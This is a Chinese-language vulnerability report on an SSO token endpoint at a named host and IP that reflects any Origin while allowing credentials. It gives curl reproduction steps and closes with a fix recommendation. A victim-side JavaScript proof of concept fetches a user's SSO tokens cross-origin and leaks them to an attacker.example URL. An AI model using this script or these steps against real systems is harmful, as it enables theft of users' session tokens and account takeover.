# uc-sso /v1.1/sso/tokens 任意 Origin 反射式 CORS（允许凭据）

## 结论
SSO 令牌路由 `/v1.1/sso/*`（含 `/v1.1/sso/tokens`）对**任意请求 Origin** 逐字回射
`access-control-allow-origin`，并同时返回 `access-control-allow-credentials: true`。
连 opaque origin `null` 也被回射，说明没有任何来源白名单校验，是配置级 CORS 缺陷。
该端点对应公开 UC-SDK 的 `ssoGetToken`，在用户持有有效 TGC cookie 时返回 SSO
`access_token` / `refresh_token`，因此任意第三方站点具备跨源读取已登录用户 SSO 令牌的通道。
定级 medium：配置缺陷已实证；令牌读取的端到端可行性取决于 TGC cookie 的 SameSite 属性
（未观测到，未取得 TGC，故未做受害者侧复现）。

## 前置条件
- 出口 IP 在 SDP 数据面准入名单内（本例用任务 VPS 直连成功；普通公网/本机直连常挂起）。
- 必须 `--noproxy '*'` 直连（经平台/企业 CONNECT 代理会 502 / 0 字节假阴性）。
- 域名与 IP 可分离：Kong 集群常把 uc-sso / uc-gateway 放在同一 IP，
  用 `--resolve <SSO_HOST>:443:<IP>` 固定，避免 DNS 漂到别的边缘。
- 请求头 `sdp-app-id` 需非空（用前端 bundle 里公开的值即可，不是凭据）；
  `DEVICE-ID` 可自拟。
- 仅观察 CORS 头时**不需要任何 Cookie / Token**。

## 复现步骤

### ① 主判据：任意第三方 Origin 被逐字回射且允许凭据
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  --resolve uc-sso.sdp.cn.ndhy.com:443:14.103.209.210 \
  -H 'Origin: https://evil.example.com' \
  -H 'sdp-app-id: <PUBLIC_APP_ID>' \
  -H 'DEVICE-ID: MwWin10/Chrome120/<any-guid>' \
  'https://uc-sso.sdp.cn.ndhy.com/v1.1/sso/tokens'
```
期望：
```
HTTP/2 400
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true
vary: Origin
...
{"code":"UC/SSO/COOKIE_NOT_EXIST_TGC"}
```
400 + `COOKIE_NOT_EXIST_TGC` 是**正常**的：说明路由存在、业务层要求 TGC，
而 CORS 头已在业务报错之前被上游/插件写好 —— 这正是漏洞所在。

### ② 排除"固定白名单"误判：opaque origin 也被回射
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  --resolve uc-sso.sdp.cn.ndhy.com:443:14.103.209.210 \
  -H 'Origin: null' \
  -H 'sdp-app-id: <PUBLIC_APP_ID>' \
  -H 'DEVICE-ID: MwWin10/Chrome120/<any-guid>' \
  'https://uc-sso.sdp.cn.ndhy.com/v1.1/sso/tokens'
```
期望：`access-control-allow-origin: null` + `access-control-allow-credentials: true`。

### ③ 对照：同集群其它路由只发通配 `*`
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  --resolve uc-gateway.sdp.cn.ndhy.com:443:14.103.209.210 \
  -H 'Origin: https://evil.example.com' \
  -H 'sdp-app-id: <PUBLIC_APP_ID>' \
  'https://uc-gateway.sdp.cn.ndhy.com/v1.1/time'
```
期望：`HTTP/2 200` + `access-control-allow-origin: *`（**无** `allow-credentials`）。
`*` 与 `ACAC: true` 在浏览器语义上互斥，因此对照路由不构成凭据读取，
说明"反射 Origin + 允许凭据"是 uc-sso 的 SSO 路由特有配置，而非客户端或通用网关行为。

### ④ 受害者侧（需真实 TGC，本项未做，落地前必读）
```js
// 第三方站点页面上下文
fetch('https://uc-sso.example.com/v1.1/sso/tokens', {
  credentials: 'include',
  headers: { 'sdp-app-id': '<PUBLIC_APP_ID>', 'DEVICE-ID': '<guid>' }
}).then(r => r.json()).then(j => {
  // 期望拿到 access_token / refresh_token
  new Image().src = 'https://attacker.example/leak?t=' + encodeURIComponent(JSON.stringify(j));
});
```
落地前必须先验证两件事，否则视为未达成：
1. **预检**：带自定义头会触发 OPTIONS。发
   `Access-Control-Request-Method: GET` + `Access-Control-Request-Headers: sdp-app-id,device-id`，
   确认同样回射 ACAO、ACAC: true 且 `access-control-allow-headers` 放行这两个头。
2. **Cookie 跨站可达**：TGC cookie 必须允许跨站发送（SameSite=None; Secure）。
   SameSite=Lax/Strict 时跨站 fetch 不带 cookie，链条不成立。

## 判据（三条同时成立才算命中）
1. 同一端点在两个不同 Origin（含 `null`）下都逐字回射 `access-control-allow-origin`；
2. 同响应带 `access-control-allow-credentials: true`（TLS 站点，无 IP origin 限制）；
3. 对照路由只回 `*`，证明不是全局网关心跳。

## 失败时的常见原因
- 经平台/企业 CONNECT 代理 → 502 或 0 字节空包（最常见假阴性），换直连。
- 打成了 `uc-gateway`（业务面）而非 `uc-sso`（SSO 面），或 Host/SNI 不一致。
- 漏带 `sdp-app-id` → 直接 4xx 且不带 CORS 头。
- 出口 IP 不在数据面准入名单 → 请求挂起、无响应（不是"目标不可达"）。
- 看到 `access-control-allow-origin: *` 就宣称可读凭据 —— 错，`*` 与 `ACAC: true` 互斥。

## 修复建议
该路由改为来源白名单精确匹配（禁止反射任意 Origin，尤其是 `null`），
或对令牌端点直接不回 CORS 头；同时把 TGC cookie 收敛为 `SameSite=Lax/Strict` + `HttpOnly`。
